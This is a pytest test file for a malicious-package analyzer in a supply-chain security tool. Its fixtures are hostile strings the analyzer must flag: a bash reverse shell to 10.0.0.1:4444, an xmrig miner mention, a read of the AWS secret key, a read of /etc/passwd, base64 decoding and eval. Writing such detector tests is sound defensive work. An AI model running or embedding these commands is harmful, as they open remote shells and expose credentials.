"""Tests for malicious code analyzer."""

import pytest

from chainbreaker.analyzers.malicious.analyzer import MaliciousCodeAnalyzer
from chainbreaker.core.cache import Cache
from chainbreaker.core.http import HTTPClient


@pytest.fixture
def analyzer():
    http = HTTPClient()
    cache = Cache(db_path=":memory:")
    return MaliciousCodeAnalyzer(http=http, cache=cache, config={})


@pytest.mark.asyncio
async def test_detects_eval(analyzer):
    """Should detect eval() calls."""
    data = {"readme": "Use eval(code) to run dynamic scripts"}
    findings = await analyzer.analyze("test-pkg", "npm", data)
    eval_findings = [f for f in findings if "eval" in f.title.lower()]
    assert len(eval_findings) > 0


@pytest.mark.asyncio
async def test_detects_base64(analyzer):
    """Should detect base64 obfuscation."""
    data = {"readme": 'const decoded = Buffer.from(encoded, "base64")'}
    findings = await analyzer.analyze("test-pkg", "npm", data)
    b64_findings = [f for f in findings if "base64" in f.title.lower()]
    assert len(b64_findings) > 0


@pytest.mark.asyncio
async def test_detects_reverse_shell(analyzer):
    """Should detect bash reverse shell patterns."""
    data = {"readme": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}
    findings = await analyzer.analyze("test-pkg", "npm", data)
    shell_findings = [f for f in findings if "reverse shell" in f.title.lower()]
    assert len(shell_findings) > 0


@pytest.mark.asyncio
async def test_detects_cryptominer(analyzer):
    """Should detect cryptominer signatures."""
    data = {"readme": "Starting xmrig miner on port 3333 with hashrate 100"}
    findings = await analyzer.analyze("test-pkg", "npm", data)
    miner_findings = [f for f in findings if "cryptominer" in f.title.lower()]
    assert len(miner_findings) > 0


@pytest.mark.asyncio
async def test_detects_env_exfil(analyzer):
    """Should detect environment variable exfiltration."""
    data = {"readme": 'const key = process.env["AWS_SECRET_ACCESS_KEY"]'}
    findings = await analyzer.analyze("test-pkg", "npm", data)
    env_findings = [f for f in findings if "environment" in f.title.lower()]
    assert len(env_findings) > 0


@pytest.mark.asyncio
async def test_detects_file_access(analyzer):
    """Should detect sensitive file access."""
    data = {"readme": 'fs.readFileSync("/etc/passwd", "utf8")'}
    findings = await analyzer.analyze("test-pkg", "npm", data)
    file_findings = [
        f for f in findings if "file" in f.title.lower() or "sensitive" in f.title.lower()
    ]
    assert len(file_findings) > 0


@pytest.mark.asyncio
async def test_detects_hardcoded_creds(analyzer):
    """Should detect hardcoded credentials."""
    data = {"info": {"description": 'api_key: "supersecretkey12345678"'}}
    findings = await analyzer.analyze("test-pkg", "pypi", data)
    cred_findings = [
        f for f in findings if "credential" in f.title.lower() or "hardcoded" in f.title.lower()
    ]
    assert len(cred_findings) > 0


@pytest.mark.asyncio
async def test_no_false_positive_clean_package(analyzer):
    """Clean package should have no high/critical findings."""
    data = {"readme": "A simple utility library for string manipulation."}
    findings = await analyzer.analyze("clean-pkg", "npm", data)
    severe = [f for f in findings if f.severity in ("critical", "high")]
    assert len(severe) == 0


@pytest.mark.asyncio
async def test_detects_suspicious_urls(analyzer):
    """Should detect suspicious URLs to paste services."""
    data = {"homepage": "https://pastebin.com/abc123"}
    findings = await analyzer.analyze("test-pkg", "npm", data)
    url_findings = [
        f for f in findings if "url" in f.title.lower() or "suspicious" in f.title.lower()
    ]
    assert len(url_findings) > 0
